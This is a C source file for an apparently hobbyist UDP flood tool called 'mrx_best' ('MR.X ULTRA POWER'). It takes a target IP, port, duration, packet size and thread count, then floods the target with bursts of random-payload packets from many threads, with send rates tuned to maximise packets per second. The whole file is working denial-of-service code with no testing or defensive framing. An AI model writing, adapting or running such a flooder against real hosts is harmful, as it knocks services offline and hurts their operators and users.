#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <pthread.h>
#include <time.h>
#include <fcntl.h>
#include <sys/mman.h>

#define BUFFER_ROTATION 5
#define PRE_ALLOC_COUNT 100000

char *TARGET_IP;
int TARGET_PORT;
int DURATION_TIME;
int PACKET_SIZE;
int THREAD_COUNT;

volatile unsigned long long total_packets = 0;
volatile unsigned long long current_pps = 0;
pthread_t monitor_thread;
int monitor_running = 1;

char **packet_pool = NULL;

void init_packet_pool() {
    packet_pool = malloc(PRE_ALLOC_COUNT * sizeof(char*));
    for(int i = 0; i < PRE_ALLOC_COUNT; i++) {
        packet_pool[i] = malloc(PACKET_SIZE);
        for(int j = 0; j < PACKET_SIZE; j++) {
            packet_pool[i][j] = rand() % 256;
        }
        mlock(packet_pool[i], PACKET_SIZE);
    }
}

void cleanup_pool() {
    for(int i = 0; i < PRE_ALLOC_COUNT; i++) {
        if(packet_pool[i]) {
            munlock(packet_pool[i], PACKET_SIZE);
            free(packet_pool[i]);
        }
    }
    free(packet_pool);
}

void *pps_monitor(void *arg) {
    unsigned long long prev_count = 0;
    
    while (monitor_running) {
        sleep(1);
        unsigned long long current_count = total_packets;
        unsigned long long pps = current_count - prev_count;
        prev_count = current_count;
        
        current_pps = pps;
        
        fprintf(stderr, "%lluK\n", pps / 1000);
        fflush(stderr);
    }
    return NULL;
}

void *send_ultra(void *arg) {
    int socks[BUFFER_ROTATION];
    struct sockaddr_in servaddr;
    time_t start_time = time(NULL);
    
    memset(&servaddr, 0, sizeof(servaddr));
    servaddr.sin_family = AF_INET;
    servaddr.sin_port = htons(TARGET_PORT);
    servaddr.sin_addr.s_addr = inet_addr(TARGET_IP);
    
    for(int s = 0; s < BUFFER_ROTATION; s++) {
        socks[s] = socket(AF_INET, SOCK_DGRAM, 0);
        int broadcast = 1;
        int sndbuf = 1000 * 1024 * 1024;
        setsockopt(socks[s], SOL_SOCKET, SO_BROADCAST, &broadcast, sizeof(broadcast));
        setsockopt(socks[s], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
        setsockopt(socks[s], SOL_SOCKET, SO_REUSEADDR, &broadcast, sizeof(broadcast));
        fcntl(socks[s], F_SETFL, O_NONBLOCK);
    }
    
    int thread_id = (int)(long)arg;
    int local_pool_index = thread_id * 1500 % PRE_ALLOC_COUNT;
    int socket_rotate = 0;
    int instant_phase = 1;
    
    while (time(NULL) - start_time < DURATION_TIME) {
        time_t elapsed = time(NULL) - start_time;
        
        if (elapsed < 2 && instant_phase) {
            for (int instant = 0; instant < 3000; instant++) {
                int current_sock = socks[socket_rotate % BUFFER_ROTATION];
                
                for (int triple = 0; triple < 3; triple++) {
                    sendto(current_sock, packet_pool[local_pool_index], PACKET_SIZE,
                           MSG_DONTWAIT, (struct sockaddr *)&servaddr, sizeof(servaddr));
                    __sync_fetch_and_add(&total_packets, 1);
                    local_pool_index = (local_pool_index + 1) % PRE_ALLOC_COUNT;
                }
                socket_rotate++;
            }
            instant_phase = 0;
            continue;
        }
        
        int hyper_loops = 400;
        int inner_loops = 200;
        int extra_burst = 50;
        
        if (elapsed < 5) {
            hyper_loops = 500;
            inner_loops = 250;
            extra_burst = 60;
        } else if (elapsed < 30) {
            hyper_loops = 450;
            inner_loops = 225;
            extra_burst = 55;
        } else if (elapsed < 90) {
            hyper_loops = 420;
            inner_loops = 210;
            extra_burst = 52;
        } else if (elapsed < 180) {
            hyper_loops = 400;
            inner_loops = 200;
            extra_burst = 50;
        } else {
            hyper_loops = 380;
            inner_loops = 190;
            extra_burst = 48;
        }
        
        if (PACKET_SIZE <= 30) {
            hyper_loops = hyper_loops * 170 / 100;
            inner_loops = inner_loops * 170 / 100;
        }
        
        if (THREAD_COUNT < 100) {
            hyper_loops = hyper_loops * 120 / 100;
        }
        
        if (current_pps < 900000) {
            hyper_loops = hyper_loops * 112 / 100;
            inner_loops = inner_loops * 112 / 100;
        }
        
        if (current_pps > 1600000) {
            hyper_loops = hyper_loops * 90 / 100;
            inner_loops = inner_loops * 90 / 100;
        }
        
        for (int mega_burst = 0; mega_burst < hyper_loops; mega_burst++) {
            int current_sock = socks[socket_rotate % BUFFER_ROTATION];
            
            sendto(current_sock, packet_pool[local_pool_index], PACKET_SIZE,
                   MSG_DONTWAIT, (struct sockaddr *)&servaddr, sizeof(servaddr));
            __sync_fetch_and_add(&total_packets, 1);
            local_pool_index = (local_pool_index + 1) % PRE_ALLOC_COUNT;
            socket_rotate++;
            
            sendto(current_sock, packet_pool[local_pool_index], PACKET_SIZE,
                   MSG_DONTWAIT, (struct sockaddr *)&servaddr, sizeof(servaddr));
            __sync_fetch_and_add(&total_packets, 1);
            local_pool_index = (local_pool_index + 1) % PRE_ALLOC_COUNT;
            socket_rotate++;
            
            for (int i = 0; i < inner_loops; i++) {
                current_sock = socks[socket_rotate % BUFFER_ROTATION];
                
                sendto(current_sock, packet_pool[local_pool_index], PACKET_SIZE,
                       MSG_DONTWAIT, (struct sockaddr *)&servaddr, sizeof(servaddr));
                __sync_fetch_and_add(&total_packets, 1);
                local_pool_index = (local_pool_index + 1) % PRE_ALLOC_COUNT;
                socket_rotate++;
                
                sendto(current_sock, packet_pool[local_pool_index], PACKET_SIZE,
                       MSG_DONTWAIT, (struct sockaddr *)&servaddr, sizeof(servaddr));
                __sync_fetch_and_add(&total_packets, 1);
                local_pool_index = (local_pool_index + 1) % PRE_ALLOC_COUNT;
                socket_rotate++;
            }
            
            for (int extra = 0; extra < extra_burst; extra++) {
                current_sock = socks[socket_rotate % BUFFER_ROTATION];
                
                sendto(current_sock, packet_pool[local_pool_index], PACKET_SIZE,
                       MSG_DONTWAIT, (struct sockaddr *)&servaddr, sizeof(servaddr));
                __sync_fetch_and_add(&total_packets, 1);
                local_pool_index = (local_pool_index + 1) % PRE_ALLOC_COUNT;
                socket_rotate++;
                
                sendto(current_sock, packet_pool[local_pool_index], PACKET_SIZE,
                       MSG_DONTWAIT, (struct sockaddr *)&servaddr, sizeof(servaddr));
                __sync_fetch_and_add(&total_packets, 1);
                local_pool_index = (local_pool_index + 1) % PRE_ALLOC_COUNT;
                socket_rotate++;
            }
        }
    }
    
    for(int s = 0; s < BUFFER_ROTATION; s++) {
        close(socks[s]);
    }
    return NULL;
}

int main(int argc, char *argv[]) {
    if (argc != 6) {
        fprintf(stderr, "Use: ./mrx_best [IP] [PORT] [TIME] [SIZE] [THREADS]\n");
        exit(EXIT_FAILURE);
    }

    TARGET_IP = argv[1];
    TARGET_PORT = atoi(argv[2]);
    DURATION_TIME = atoi(argv[3]);
    PACKET_SIZE = atoi(argv[4]);
    THREAD_COUNT = atoi(argv[5]);

    if (TARGET_PORT <= 0 || DURATION_TIME <= 0 || PACKET_SIZE <= 0 || THREAD_COUNT <= 0) {
        fprintf(stderr, "Error: Invalid values\n");
        exit(EXIT_FAILURE);
    }

    printf("MR.X ULTRA POWER STARTED ⚡⚡⚡\n");
    fflush(stdout);
    
    srand(time(NULL));
    init_packet_pool();

    pthread_create(&monitor_thread, NULL, pps_monitor, NULL);

    pthread_t *threads = malloc(THREAD_COUNT * sizeof(pthread_t));
    
    for (int i = 0; i < THREAD_COUNT; i++) {
        pthread_create(&threads[i], NULL, send_ultra, (void*)(long)i);
        usleep(100);
    }

    sleep(DURATION_TIME);
    monitor_running = 0;
    
    for (int j = 0; j < THREAD_COUNT; j++) {
        pthread_cancel(threads[j]);
        pthread_join(threads[j], NULL);
    }

    pthread_join(monitor_thread, NULL);
    cleanup_pool();
    free(threads);
    
    unsigned long long avg_pps = total_packets / DURATION_TIME;
    fprintf(stderr, "FINAL|%lluK\n", avg_pps/1000);
    
    printf("MR.X ULTRA COMPLETED ⚡⚡⚡\n");
    fflush(stdout);

    return 0;
}